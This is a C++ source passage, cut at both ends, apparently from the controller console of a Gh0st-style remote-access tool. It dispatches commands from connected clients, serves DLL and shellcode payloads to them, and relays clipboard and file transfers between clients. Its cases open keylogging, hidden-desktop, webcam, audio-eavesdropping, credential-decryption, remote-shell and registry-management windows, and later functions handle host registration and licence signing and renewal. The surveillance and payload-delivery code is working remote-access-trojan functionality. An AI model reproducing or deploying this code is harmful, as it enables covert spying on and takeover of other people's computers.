            }
        } else {
            // C2C - 转发到目标客户端
            context* dstCtx = FindHost(query->dstClientID);
            if (dstCtx) {
                dstCtx->Send2Client(szBuffer, len);
                Mprintf("[V2] 转发续传查询: -> %llu\n", query->dstClientID);
            } else {
                Mprintf("[V2] 续传查询目标不在线: %llu\n", query->dstClientID);
            }
        }
        break;
    }
    case COMMAND_CLIPBOARD_V2: {
        // V2 剪贴板请求（C2C 触发）
        // 注意：C2C_PREPARE 已由 Ctrl+V 处理器发送，此处仅需转发
        ClipboardRequestV2* req = (ClipboardRequestV2*)szBuffer;
        Mprintf("[V2] C2C 剪贴板请求: src=%llu, dst=%llu, transferID=%llu\n",
            req->srcClientID, req->dstClientID, req->transferID);

        // 仅转发到源客户端（如果是从 Ctrl+V 处理器直接发送给远程桌面会话的，
        // 这里不会执行；如果是其他路径，这里会转发）
        context* srcCtx = FindHost(req->srcClientID);
        if (srcCtx) {
            srcCtx->Send2Client(szBuffer, len);
        }
        break;
    }
    case COMMAND_C2C_TEXT: {
        // C2C 文本剪贴板: [cmd:1][dstClientID:8][textLen:4][text:N]
        if (len < 13) break;  // 最小包长度
        uint64_t dstClientID;
        uint32_t textLen;
        memcpy(&dstClientID, szBuffer + 1, 8);
        memcpy(&textLen, szBuffer + 9, 4);

        Mprintf("[C2C] 文本转发: -> %llu (%u 字节)\n", dstClientID, textLen);

        // 转发到目标客户端
        context* dstCtx = FindHost(dstClientID);
        if (dstCtx) {
            dstCtx->Send2Client(szBuffer, len);
        } else {
            Mprintf("[C2C] 文本目标不在线: %llu\n", dstClientID);
        }
        break;
    }
    case COMMAND_FILE_COMPLETE_V2: {
        // V2 文件完成校验
        if (len < sizeof(FileCompletePacketV2)) break;
        FileCompletePacketV2* pkt = (FileCompletePacketV2*)szBuffer;

        if (pkt->dstClientID == 0) {
            // 目标是主控端：本地校验
            bool verifyOk = HandleFileCompleteV2((char*)szBuffer, len, 0);
            Mprintf("[V2] 文件校验%s: transferID=%llu, fileIndex=%u\n",
                verifyOk ? "通过" : "失败", pkt->transferID, pkt->fileIndex);
        } else {
            // C2C：转发到目标客户端
            context* dstCtx = FindHost(pkt->dstClientID);
            if (dstCtx) {
                dstCtx->Send2Client(szBuffer, len);
                Mprintf("[V2] 转发校验包: -> %llu, transferID=%llu\n",
                    pkt->dstClientID, pkt->transferID);
            } else {
                Mprintf("[V2] 校验包目标不在线: %llu\n", pkt->dstClientID);
            }
        }
        break;
    }
    case TOKEN_GETVERSION: { // 获取版本【L】
        // TODO 维持心跳
        bool is64Bit = ContextObject->InDeCompressedBuffer.GetBYTE(1);
        Buffer* bin = m_ServerBin[is64Bit ? PAYLOAD_DLL_X64 : PAYLOAD_DLL_X86];
        DllSendData dll = { TASK_MAIN, L"ServerDll.dll", is64Bit, bin->length()-6 };
        BYTE *resp = new BYTE[1 + sizeof(DllSendData) + dll.DataSize];
        resp[0] = 0;
        memcpy(resp+1, &dll, sizeof(DllSendData));
        memcpy(resp+1+sizeof(DllSendData), bin->c_str() + 6, dll.DataSize);
        ContextObject->Send2Client(resp, 1 + sizeof(DllSendData) + dll.DataSize);
        SAFE_DELETE_ARRAY(resp);
        break;
    }
    case CMD_AUTHORIZATION: { // 获取授权【L】
        int n = ContextObject->InDeCompressedBuffer.GetBufferLength();
        if (n < 100) break;
        // 扩大到 400 字节以容纳 V2 签名（约 92 字节）和 Authorization（约 150 字节）
        char resp[400] = { 0 }, *devId = resp + 5, *pwdHash = resp + 32;
        ContextObject->InDeCompressedBuffer.CopyBuffer(resp, min(n, sizeof(resp)), 0);
        unsigned short* days = (unsigned short*)(resp + 1);
        unsigned short* num = (unsigned short*)(resp + 3);
        BYTE msg[12] = {};
        memcpy(msg, resp, 5);
        memcpy(msg+8, resp+96, 4);
        uint32_t now = clock();
        uint32_t tm = *(uint32_t*)(resp + 96);
        if (now < tm || now - tm > 30000) {
            Mprintf("Get authorization timeout[%s], devId: %s, pwdHash:%s", ContextObject->GetPeerName().c_str(),
                    devId, pwdHash);
            break;
        }
        uint64_t signature = *(uint64_t*)(resp + 24);
        if (devId[0] == 0 || pwdHash[0] == 0 || !VerifyMessage(m_superPass, msg, sizeof(msg), signature)) {
            Mprintf("Get authorization failed[%s], devId: %s, pwdHash:%s\n", ContextObject->GetPeerName().c_str(),
                    devId, pwdHash);
            break;
        }
        char hostNum[10] = {};
        sprintf(hostNum, "%04d", *num);
        // 密码形式：20250209 - 20350209: SHA256: HostNum
        std::string hash = std::string(pwdHash, pwdHash+64);
        std::string password = getDateStr(0) + " - " + getDateStr(*days) + ": " + hash + ": " + hostNum;
        std::string deviceID(devId, devId+19);
        std::string finalKey = deriveKey(password, deviceID);
        std::string fixedKey = getDateStr(0) + std::string("-") + getDateStr(*days) + "-" + hostNum +
                               std::string("-") + getFixedLengthID(finalKey);
        memcpy(devId, fixedKey.c_str(), fixedKey.length());
        devId[fixedKey.length()] = 0;

        // 检查该设备原授权是 V1 还是 V2
        std::string origPasscode, origHmac, origRemark;
        bool isV2 = false;
        if (LoadLicenseInfo(deviceID, origPasscode, origHmac, origRemark)) {
            isV2 = (origHmac.length() >= 3 && origHmac.substr(0, 3) == "v2:");
        }

        std::string hmac;
        if (isV2) {
            // V2 续期：使用 ECDSA 签名
            std::string privateKeyPath = m_v2KeyPath;
            if (!privateKeyPath.empty()) {
                hmac = signPasswordV2(deviceID, fixedKey, privateKeyPath.c_str());
                if (hmac.empty()) {
                    Mprintf("V2 续期签名失败: %s\n", deviceID.c_str());
                    // 降级到 V1
                    uint64_t pwdHmac = SignMessage(m_superPass, (BYTE*)fixedKey.c_str(), (int)fixedKey.length());
                    hmac = std::to_string(pwdHmac);
                }
            } else {
                Mprintf("V2 私钥未配置，无法续期 V2 授权: %s\n", deviceID.c_str());
                // 降级到 V1
                uint64_t pwdHmac = SignMessage(m_superPass, (BYTE*)fixedKey.c_str(), (int)fixedKey.length());
                hmac = std::to_string(pwdHmac);
            }
        } else {
            // V1 续期：使用 HMAC
            uint64_t pwdHmac = SignMessage(m_superPass, (BYTE*)fixedKey.c_str(), (int)fixedKey.length());
            hmac = std::to_string(pwdHmac);
        }

        memcpy(resp + 64, hmac.c_str(), hmac.length());
        resp[64+hmac.length()] = 0;

        // 构建 Authorization（多层授权）- 让下级主控知道向谁进行授权校验
        // 注意：isV2Auth 判断的是当前服务端是否是授权服务器（有 V2 私钥），而非被授权设备的原授权类型
        bool isV2Auth = !m_v2KeyPath.empty();
        std::string authStr = BuildAuthorizationResponse(deviceID, fixedKey, hash, isV2Auth);
        size_t authOffset = 64 + hmac.length() + 1;  // hmac 后的 null 终止符之后
        if (!authStr.empty() && authOffset + authStr.length() + 1 < sizeof(resp)) {
            memcpy(resp + authOffset, authStr.c_str(), authStr.length() + 1);
            Mprintf("[CMD_AUTH] 发送授权响应: deviceID=%s, passcode=%s, auth=%zu bytes\n",
                    deviceID.c_str(), fixedKey.c_str(), authStr.length());
        } else {
            Mprintf("[CMD_AUTH] 发送授权响应: deviceID=%s, passcode=%s (无 Authorization)\n",
                    deviceID.c_str(), fixedKey.c_str());
        }
        ContextObject->Send2Client((LPBYTE)resp, sizeof(resp));

        // 注意：不在这里清除预设续期记录
        // 因为这里的 deviceID 来自请求包（客户端硬件ID），和心跳中的 SN（授权SN）可能不同
        // 预设续期已在 SendPendingRenewal 发送触发包后清除（使用正确的 SN）

        Sleep(20);
        break;
    }
    case CMD_EXECUTE_DLL: { // 请求DLL（执行代码）【L】
        case CMD_EXECUTE_DLL_NEW:
            DllExecuteInfo *info = (DllExecuteInfo*)ContextObject->InDeCompressedBuffer.GetBuffer(1);
            if (std::string(info->Name) == TINY_DLL_NAME) {
                auto tinyRun = ReadTinyRunDll(info->Pid);
                Buffer* buf = tinyRun->Data;
                ContextObject->Send2Client(buf->Buf(), tinyRun->Data->length());
                SAFE_DELETE(tinyRun);
                break;
            } else if (std::string(info->Name) == FRPC_DLL_NAME) {
                auto frpc = ReadFrpcDll(info->CallType);
                Buffer* buf = frpc->Data;
                // 只有 CMD_EXECUTE_DLL_NEW 才有 Parameters 字段，需要保留
                if (cmd == CMD_EXECUTE_DLL_NEW) {
                    DllExecuteInfoNew* p = (DllExecuteInfoNew*)(buf->Buf() + 1);
                    memcpy(p->Parameters, ((DllExecuteInfoNew*)info)->Parameters, sizeof(p->Parameters));
                }
                ContextObject->Send2Client(buf->Buf(), frpc->Data->length());
                SAFE_DELETE(frpc);
                break;
            }
            for (std::vector<DllInfo*>::const_iterator i=m_DllList.begin(); i!=m_DllList.end(); ++i) {
                DllInfo* dll = *i;
                if (dll->Name == info->Name) {
                    // TODO 如果是UDP，发送大包数据基本上不可能成功
                    ContextObject->Send2Client(dll->Data->Buf(), dll->Data->length());
                    break;
                }
            }
            auto dll = ReadPluginDll(PluginPath() + "\\" + info->Name, { SHELLCODE, 0, CALLTYPE_DEFAULT, {}, {}, info->Pid, info->Is32Bit });
            if (dll) {
                Buffer* buf = dll->Data;
                ContextObject->Send2Client(buf->Buf(), dll->Data->length());
                SAFE_DELETE(dll);
            }
            Sleep(20);
            break;
        }
    case COMMAND_PROXY: { // 代理映射【x】
        g_2015RemoteDlg->SendMessage(WM_OPENPROXYDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_HEARTBEAT:
    case 137: // 心跳【L】
        g_2015RemoteDlg->PostMessageA(WM_UPDATE_ACTIVEWND, 0, (LPARAM)ContextObject);
        break;
    case SOCKET_DLLLOADER: {// 请求DLL【L】
        auto len = ContextObject->InDeCompressedBuffer.GetBufferLength();
        bool is64Bit = len > 1 ? ContextObject->InDeCompressedBuffer.GetBYTE(1) : false;
        int typ = (len > 2 ? ContextObject->InDeCompressedBuffer.GetBYTE(2) : MEMORYDLL);
        bool isRelease = len > 3 ? ContextObject->InDeCompressedBuffer.GetBYTE(3) : true;
        char version[12] = {};
        ContextObject->InDeCompressedBuffer.CopyBuffer(version, 12, 4);

        std::string clientIP = ContextObject->GetPeerName();
        BOOL send = FALSE;

        // 检查是否被限流（只限制真实发送 DLL 的请求）
        if (IsDllRequestLimited(clientIP)) {
            Mprintf("'%s' Request %s [is64Bit:%d isRelease:%d] SendServerDll: RateLimited\n",
                    clientIP.c_str(), typ == SHELLCODE ? "SC" : "DLL", is64Bit, isRelease);
        } else {
            send = SendServerDll(ContextObject, typ==MEMORYDLL, is64Bit);
            if (send) {
                RecordDllRequest(clientIP);  // 只有真正发送了才记录
            }
            Mprintf("'%s' Request %s [is64Bit:%d isRelease:%d] SendServerDll: %s\n",
                    clientIP.c_str(), typ == SHELLCODE ? "SC" : "DLL", is64Bit, isRelease, send ? "Yes" : "No");
        }
        break;
    }
    case COMMAND_BYE: { // 主机下线【L】
        CancelIo((HANDLE)ContextObject->sClientSocket);
        closesocket(ContextObject->sClientSocket);
        Sleep(10);
        break;
    }
    case TOKEN_DRAWING_BOARD: { // 远程画板【x】
        g_2015RemoteDlg->SendMessage(WM_OPENDRAWINGBOARD, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_DRIVE_LIST_PLUGIN: { // 文件管理【x】
        ContextObject->EnableZstdContext(6);
        g_2015RemoteDlg->SendMessage(WM_OPENFILEMGRDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_BITMAPINFO_HIDE: { // 虚拟桌面【x】
        ContextObject->SetNoDelay(TRUE);
        ContextObject->EnableZstdContext(-1);
        g_2015RemoteDlg->SendMessage(WM_OPENHIDESCREENDLG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_SYSINFOLIST: { // 主机管理【x】
        g_2015RemoteDlg->SendMessage(WM_OPENMACHINEMGRDLG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_CHAT_START: { // 远程交谈【x】
        g_2015RemoteDlg->SendMessage(WM_OPENCHATDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_DECRYPT: { // 解密数据【x】
        g_2015RemoteDlg->SendMessage(WM_OPENDECRYPTDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_KEYBOARD_START: {// 键盘记录【x】
        g_2015RemoteDlg->SendMessage(WM_OPENKEYBOARDDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_LOGIN: { // 上线包【L】
        g_2015RemoteDlg->SendMessage(WM_USERTOONLINELIST, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_BITMAPINFO: { // 远程桌面【x】
        ContextObject->SetNoDelay(TRUE);
        ContextObject->EnableZstdContext(-1);
        g_2015RemoteDlg->SendMessage(WM_OPENSCREENSPYDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_DRIVE_LIST: { // 文件管理【x】
        ContextObject->EnableZstdContext(6);
        g_2015RemoteDlg->SendMessage(WM_OPENFILEMANAGERDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_TALK_START: { // 发送消息【x】
        g_2015RemoteDlg->SendMessage(WM_OPENTALKDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_SHELL_START: { // Windows 远程终端
        g_2015RemoteDlg->SendMessage(WM_OPENSHELLDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_TERMINAL_START: { // Linux PTY 终端 (WebView2 + xterm.js)
        // 检查 WebView2 和 DLL，都满足则使用现代终端，否则退化到经典终端
        if (IsWebView2Available() && LoadTerminalModule()) {
            g_2015RemoteDlg->SendMessage(WM_OPENTERMINALDIALOG, 0, (LPARAM)ContextObject);
        } else {
            g_2015RemoteDlg->PostMessageA(WM_SHOWMESSAGE, 
                (WPARAM)new CharMsg("To use Modern Terminal - WebView2 and TerminalModule.dll are required"), NULL);
            g_2015RemoteDlg->SendMessage(WM_OPENSHELLDIALOG, 0, (LPARAM)ContextObject);
        }
        break;
    }
    case TOKEN_WSLIST:  // 窗口管理【x】
    case TOKEN_PSLIST: { // 进程管理【x】
        g_2015RemoteDlg->SendMessage(WM_OPENSYSTEMDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_AUDIO_START: { // 语音监听【x】
        g_2015RemoteDlg->SendMessage(WM_OPENAUDIODIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_REGEDIT: { // 注册表管理【x】
        g_2015RemoteDlg->SendMessage(WM_OPENREGISTERDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_SERVERLIST: { // 服务管理【x】
        g_2015RemoteDlg->SendMessage(WM_OPENSERVICESDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case TOKEN_WEBCAM_BITMAPINFO: { // 摄像头【x】
        g_2015RemoteDlg->SendMessage(WM_OPENWEBCAMDIALOG, 0, (LPARAM)ContextObject);
        break;
    }
    case CMD_PADDING: { // 随机填充
        Mprintf("Receive padding command '%s' [%d]: Len=%d\n", ContextObject->GetPeerName().c_str(), cmd, len);
        break;
    }
    default: {
        Mprintf("Receive unknown command '%s' [%d]: Len=%d\n", ContextObject->GetPeerName().c_str(), cmd, len);
        if (cmd == TOKEN_NEXTSCREEN) {
            ContextObject->CancelIO(); // 远程桌面可能关闭了，收到后直接断开连接，避免占用网络带宽
        }
    }
    }
    auto duration = clock() - tick;
    if (duration > 100) {
        Mprintf("[%s] Command '%s' [%d] cost %d ms\n", __FUNCTION__, ContextObject->GetPeerName().c_str(), cmd, duration);
    }
}

LRESULT CMy2015RemoteDlg::OnUserToOnlineList(WPARAM wParam, LPARAM lParam)
{
    CString strIP,  strAddr,  strPCName, strOS, strCPU, strVideo, strPing;
    CONTEXT_OBJECT* ContextObject = (CONTEXT_OBJECT*)lParam; //注意这里的  ClientContext  正是发送数据时从列表里取出的数据

    if (ContextObject == NULL || isClosed) {
        return -1;
    }

    try {
        strIP = ContextObject->GetPeerName().c_str();
        // 不合法的数据包
        if (ContextObject->InDeCompressedBuffer.GetBufferLength() < sizeof(LOGIN_INFOR)) {
            Mprintf("*** Received [%s] invalid login data! ***\n", strIP.GetString());
            return -1;
        }

        LOGIN_INFOR* LoginInfor = new LOGIN_INFOR;
        ContextObject->InDeCompressedBuffer.CopyBuffer((LPBYTE)LoginInfor, sizeof(LOGIN_INFOR), 0);

        auto curID = GetMasterId();
        ContextObject->MasterID = LoginInfor->szMasterID[0] ? LoginInfor->szMasterID : curID;
        if (ContextObject->MasterID != curID) {
            Mprintf("*** Received master '%s' client! ***\n", LoginInfor->szMasterID);
        }

        //主机名称
        strPCName = LoginInfor->szPCName;

        //版本信息
        strOS = LoginInfor->OsVerInfoEx;

        //CPU
        if (LoginInfor->dwCPUMHz != -1) {
            strCPU.FormatL("%dMHz", LoginInfor->dwCPUMHz);
        } else {
            strCPU = "Unknown";
        }

        //网速
        strPing.FormatL("%d", LoginInfor->dwSpeed);

        strVideo = m_settings.DetectSoftware ? _TR("无") : LoginInfor->bWebCamIsExist ? _TR("有") : _TR("无");

        strAddr.FormatL("%d", ContextObject->GetPort());
        auto v = LoginInfor->ParseReserved(RES_MAX);
        AddList(strIP,strAddr,strPCName,strOS,strCPU,strVideo,strPing,LoginInfor->moduleVersion,LoginInfor->szStartTime, v, ContextObject);
        delete LoginInfor;
        return S_OK;
    } catch(...) {
        Mprintf("[ERROR] OnUserToOnlineList catch an error: %s\n", ContextObject->GetPeerName().c_str());
    }
    return -1;
}


// 根据列表显示索引获取 context（考虑分组过滤）
context* CMy2015RemoteDlg::GetContextByListIndex(int iItem)
{
    if (iItem < 0 || iItem >= (int)m_FilteredIndices.size()) {
        return nullptr;
    }
    size_t realIdx = m_FilteredIndices[iItem];
    if (realIdx >= m_HostList.size()) {
        return nullptr;
    }
    return m_HostList[realIdx];
}

// 从 m_HostList 中移除 context 并更新索引映射
bool CMy2015RemoteDlg::RemoveFromHostList(context* ctx)
{
    if (!ctx) return false;
    uint64_t clientID = ctx->GetClientID();
    // 通知 Web 服务（批量通知，由定时器触发）
    if (WebService().IsRunning()) {
        WebService().MarkDeviceOffline(clientID);
    }

    // 方案1：通过索引快速查找（如果索引有效且匹配）
    auto indexIt = m_ClientIndex.find(clientID);
    if (indexIt != m_ClientIndex.end()) {
        size_t idx = indexIt->second;
        if (idx < m_HostList.size() && m_HostList[idx] == ctx) {
            // 索引有效且指向正确的 context
            m_HostList.erase(m_HostList.begin() + idx);
            m_ClientIndex.erase(indexIt);
            // 更新后续元素的索引
            for (size_t i = idx; i < m_HostList.size(); ++i) {
                context* c = m_HostList[i];
                if (c) {
                    m_ClientIndex[c->GetClientID()] = i;
                }
            }
            return true;
        }
    }

    // 方案2：索引不存在或不匹配，遍历查找（处理重复 ID 的情况）
    for (size_t i = 0; i < m_HostList.size(); ++i) {
        if (m_HostList[i] == ctx) {
            m_HostList.erase(m_HostList.begin() + i);
            // 如果索引指向的是被删除的元素，也删除索引
            if (indexIt != m_ClientIndex.end() && indexIt->second == i) {
                m_ClientIndex.erase(indexIt);
            }
            // 更新后续元素的索引
            for (size_t j = i; j < m_HostList.size(); ++j) {
                context* c = m_HostList[j];
                if (c) {
                    m_ClientIndex[c->GetClientID()] = j;
                }
            }
            return true;
        }
    }
    return false;
}

LRESULT CMy2015RemoteDlg::OnUserOfflineMsg(WPARAM wParam, LPARAM lParam)
{
    // OfflineProc already removed context from m_HostList/m_PendingOnline and added to m_PendingOffline.
    // The context data is passed via heap-allocated OfflineInfo struct.
    OfflineInfo* info = (OfflineInfo*)wParam;
    if (!info) {
        return S_OK;
    }

    // Show offline notification
    if (!info->ip.IsEmpty() && info->hasLogin) {
        ShowMessage(_TR("操作成功"), info->ip + " " + _TR("主机下线") + "[" + info->aliveInfo.c_str() + "]");
        Mprintf("%s 主机下线 [%s]\n", info->ip.GetString(), info->aliveInfo.c_str());
    }

    // Close child dialog window
    HWND p = info->hWnd;
    delete info;

    if (p && ::IsWindow(p)) {
        ::PostMessageA(p, WM_CLOSE, 0, 0);
    }

    return S_OK;
}

LRESULT CMy2015RemoteDlg::UpdateUserEvent(WPARAM wParam, LPARAM lParam)
{
    CONTEXT_OBJECT* ctx = (CONTEXT_OBJECT*)lParam;
    UpdateActiveWindow(ctx);

    return S_OK;
}

// 验证 passcode 格式前缀：YYYYMMDD-YYYYMMDD
// 例如：20260306-20270307-6666-be20-0a88-a4bc-7375
static bool IsValidPasscodeFormat(const char* passcode)
{
    if (!passcode || strlen(passcode) < 17) return false;  // 至少 "YYYYMMDD-YYYYMMDD"

    // 检查第一段：8位数字 (开始日期)
    for (int i = 0; i < 8; i++) {
        if (!isdigit((unsigned char)passcode[i])) return false;
    }

    // 检查分隔符
    if (passcode[8] != '-') return false;

    // 检查第二段：8位数字 (结束日期)
    for (int i = 9; i < 17; i++) {
        if (!isdigit((unsigned char)passcode[i])) return false;
    }

    return true;
}

// 构建 Authorization 响应（多层授权）
std::string CMy2015RemoteDlg::BuildAuthorizationResponse(const std::string& sn,
                                                          const std::string& passcode, const std::string& pwdHash, bool isV2Auth)
{
    std::string authStr;

    if (isV2Auth) {
        // V2 验证成功：授权服务器返回 Authorization 给第一层
        // 从保存的 Authorization 提取下级并发数，用 passcode 中的新日期重新生成
        std::string savedAuthObf = LoadLicenseAuthorization(sn);
        std::string savedAuth = savedAuthObf.empty() ? "" : TcpClient::DeobfuscateAuthorization(savedAuthObf);

        // 从 passcode 解析新日期: "20250101-20260101-0100-xxxx"
        auto passcodeParts = splitString(passcode, '-');
        if (passcodeParts.size() >= 3 && !m_v2KeyPath.empty()) {
            std::string newStartDate = passcodeParts[0];
            std::string newEndDate = passcodeParts[1];
            std::string authHostNum;  // Authorization 中的下级并发数

            std::string savedStartDate, savedEndDate;
            if (!savedAuth.empty()) {
                // 从保存的 Authorization 提取下级并发数: "startDate|endDate|hostNum|snHashPrefix|sig"
                auto authParts = splitString(savedAuth, '|');
                if (authParts.size() >= 3) {
                    savedStartDate = authParts[0];
                    savedEndDate = authParts[1];
                    authHostNum = authParts[2];  // 保持原有的下级并发数不变
                }
            }

            bool isNewAuth = authHostNum.empty();
            if (isNewAuth) {
                // 没有保存的 Authorization，使用 passcode 中的并发数作为下级并发数
                authHostNum = passcodeParts[2];
            }

            // 检查日期是否变化
            bool dateChanged = isNewAuth || (newStartDate != savedStartDate) || (newEndDate != savedEndDate);
            if (!dateChanged) {
                // 日期未变化，直接返回已保存的 Authorization
                return savedAuthObf;
            }

            // 用新日期 + 下级并发数 重新生成 Authorization
            std::string license = newStartDate + "|" + newEndDate + "|" + authHostNum;
            std::string snHashPrefix = computeSnHashPrefix(sn);
            std::string authSig = signAuthorizationV2(license, snHashPrefix, m_v2KeyPath.c_str());
            if (!authSig.empty()) {
                authStr = license + "|" + snHashPrefix + "|" + authSig;
                // 保存更新后的 Authorization 到 license.ini
                std::string authObfuscated = TcpClient::ObfuscateAuthorization(authStr);
                UpdateLicenseAuthorization(sn, authObfuscated);
                if (isNewAuth) {
                    Mprintf("V2 生成新 Authorization: %s (hostNum=%s)\n", sn.c_str(), authHostNum.c_str());
                } else {
                    Mprintf("V2 更新 Authorization 日期: %s → %s (hostNum=%s)\n",
                            savedEndDate.c_str(), newEndDate.c_str(), authHostNum.c_str());
                }
            }
        }
    } else {
        // V1 验证成功：第一层返回 Authorization 给下级
        // 注意：授权服务器（有 V2PrivateKey）不应返回 Authorization，因为它不是"第一层"
        if (m_v2KeyPath.empty()) {
            // 没有 V2 私钥，说明是第一层服务端，可以返回 Authorization
            return BuildV1Authorization(sn);
        }
    }

    // 返回混淆后的 Authorization（网络传输）
    return authStr.empty() ? "" : TcpClient::ObfuscateAuthorization(authStr);
}

// 生成续期信息
// 返回: (newPasscode, newHmac)，如果不需要续期则返回空字符串
std::pair<std::string, std::string> CMy2015RemoteDlg::GenerateRenewalInfo(
    const std::string& sn, const std::string& passcode,
    const std::string& pwdHash, bool isV2)
{
    std::pair<std::string, std::string> result;

    // 检查是否有预设续期
    RenewalInfo renewal = GetPendingRenewal(sn);
    if (!renewal.IsValid() || m_superPass.empty()) {
        return result;
    }

    // 检查当前到期时间是否小于预设到期时间
    std::string currentExpire = ParseExpireDateFromPasscode(passcode);
    if (currentExpire >= renewal.ExpireDate) {
        return result;  // 当前到期时间不小于预设到期时间，无需续期
    }

    // pwdHash 必须有效（64 字节）
    if (pwdHash.length() != 64) {
        Mprintf("GenerateRenewalInfo: pwdHash 长度无效 (%zu)\n", pwdHash.length());
        return result;
    }

    // 计算从今天到过期日期的天数
    int year = atoi(renewal.ExpireDate.substr(0, 4).c_str());
    int month = atoi(renewal.ExpireDate.substr(4, 2).c_str());
    int day = atoi(renewal.ExpireDate.substr(6, 2).c_str());
    CTime expireTime(year, month, day, 0, 0, 0);
    CTime now = CTime::GetCurrentTime();
    CTime today(now.GetYear(), now.GetMonth(), now.GetDay(), 0, 0, 0);
    CTimeSpan span = expireTime - today;
    int days = (int)span.GetDays();
    if (days <= 0) days = 1;

    // 生成新的 passcode
    char hostNum[10] = {};
    sprintf(hostNum, "%04d", renewal.HostNum);
    std::string password = getDateStr(0) + " - " + getDateStr(days) + ": " + pwdHash + ": " + hostNum;
    std::string finalKey = deriveKey(password, sn);
    std::string newPasscode = getDateStr(0) + "-" + getDateStr(days) + "-" + hostNum + "-" + getFixedLengthID(finalKey);

    // 生成新的 hmac
    std::string newHmac;
    if (isV2) {
        // V2 续期：使用 ECDSA 签名
        std::string privateKeyPath = m_v2KeyPath;
        if (!privateKeyPath.empty()) {
            newHmac = signPasswordV2(sn, newPasscode, privateKeyPath.c_str());
            if (newHmac.empty()) {
                Mprintf("V2 续期签名失败: %s\n", sn.c_str());
                // 降级到 V1
                uint64_t hmacVal = SignMessage(m_superPass, (BYTE*)newPasscode.c_str(), (int)newPasscode.length());
                newHmac = std::to_string(hmacVal);
            }
        } else {
            Mprintf("V2 私钥未配置，降级到 V1: %s\n", sn.c_str());
            uint64_t hmacVal = SignMessage(m_superPass, (BYTE*)newPasscode.c_str(), (int)newPasscode.length());
            newHmac = std::to_string(hmacVal);
        }
    } else {
        // V1 续期：使用 HMAC
        uint64_t hmacVal = SignMessage(m_superPass, (BYTE*)newPasscode.c_str(), (int)newPasscode.length());
        newHmac = std::to_string(hmacVal);
    }

    Mprintf("[TOKEN_AUTH] 生成续期: %s, %s -> %s, %d并发数, 配额剩余%d\n",
            sn.c_str(), currentExpire.c_str(), renewal.ExpireDate.c_str(), renewal.HostNum, renewal.Quota - 1);

    // 配额递减，配额用完后自动清除预设续期记录
    DecrementPendingQuota(sn);

    result.first = newPasscode;
    result.second = newHmac;
    return result;
}

// 统一的授权验证函数
// source: 验证来源 ("AUTH"=TOKEN_AUTH, "HB"=心跳)
// 返回: (authorized, isV2, isTrail, expired)
// expired=true 表示签名有效但已过期（可用于续期）
std::tuple<bool, bool, bool, bool> CMy2015RemoteDlg::VerifyClientAuth(context* host,
    const std::string& sn, const std::string& passcode, uint64_t hmac,
    const std::string& hmacV2, const std::string& ip, const char* source)
{
    bool authorized = false;
    bool isV2 = false;
    bool isTrail = false;
    bool expired = false;

    if (hmac == 0 && !hmacV2.empty() && hmacV2.substr(0, 3) == "v2:") {
        // V2 授权验证
        isV2 = true;
        authorized = AuthorizeClientV2(host, sn, passcode, hmacV2, &expired);
        if (authorized) {
            if (host) {
                m_ClientMap->SetClientMapInteger(host->GetClientID(), MAP_AUTH, TRUE);
            }
            isTrail = IsTrail(passcode.c_str());
        }
        if (ShouldLogAuth(sn, authorized)) {
            if (authorized) {
                Mprintf("[%s] %s V2 授权成功: %s [%s]\n", source, passcode.c_str(), sn.c_str(), ip.c_str());
                std::string tip = passcode + std::string(_L(" V2 授权成功: ")) + sn + "[" + ip + "]";
                PostMessageA(WM_SHOWMESSAGE, (WPARAM)new CharMsg(tip.c_str()), NULL);
            } else {
                Mprintf("[%s] %s V2 授权失败: %s [%s]\n", source, passcode.c_str(), sn.c_str(), ip.c_str());
                std::string tip = passcode + std::string(_L(" V2 授权失败: ")) + sn + "[" + ip + "]";
                PostMessageA(WM_SHOWMESSAGE, (WPARAM)new CharMsg(tip.c_str()), NULL);
            }
        }
    } else if (!passcode.empty() && IsValidPasscodeFormat(passcode.c_str())) {
        // V1 授权验证
        isV2 = false;
        authorized = AuthorizeClient(host, sn, passcode, hmac, &expired);
        if (authorized) {
            if (host) {
                m_ClientMap->SetClientMapInteger(host->GetClientID(), MAP_AUTH, TRUE);
            }
            isTrail = IsTrail(passcode.c_str());
        }
        if (ShouldLogAuth(sn, authorized)) {
            if (authorized) {
                Mprintf("[%s] %s V1 授权成功: %s [%s]\n", source, passcode.c_str(), sn.c_str(), ip.c_str());
                std::string tip = passcode + std::string(_L(" V1 授权成功: ")) + sn + "[" + ip + "]";
                PostMessageA(WM_SHOWMESSAGE, (WPARAM)new CharMsg(tip.c_str()), NULL);
            } else {
                Mprintf("[%s] %s V1 授权失败: %s [%s]\n", source, passcode.c_str(), sn.c_str(), ip.c_str());
                std::string tip = passcode + std::string(_L(" V1 授权失败: ")) + sn + "[" + ip + "]";
                PostMessageA(WM_SHOWMESSAGE, (WPARAM)new CharMsg(tip.c_str()), NULL);
            }
        }
    }

    return std::make_tuple(authorized, isV2, isTrail, expired);
}

// 检查并发送预设续期（多点验证）
void CMy2015RemoteDlg::SendPendingRenewal(CONTEXT_OBJECT* ctx, const std::string& sn,
                                          const std::string& passcode, const char* source)
{
    RenewalInfo renewal = GetPendingRenewal(sn);
    if (!renewal.IsValid() || m_superPass.empty()) {
        return;
    }

    std::string currentExpire = ParseExpireDateFromPasscode(passcode);
    if (currentExpire >= renewal.ExpireDate) {
        return;  // 当前到期时间不小于预设到期时间，无需续期
    }

    // 计算从今天到过期日期的天数
    int year = atoi(renewal.ExpireDate.substr(0, 4).c_str());
    int month = atoi(renewal.ExpireDate.substr(4, 2).c_str());
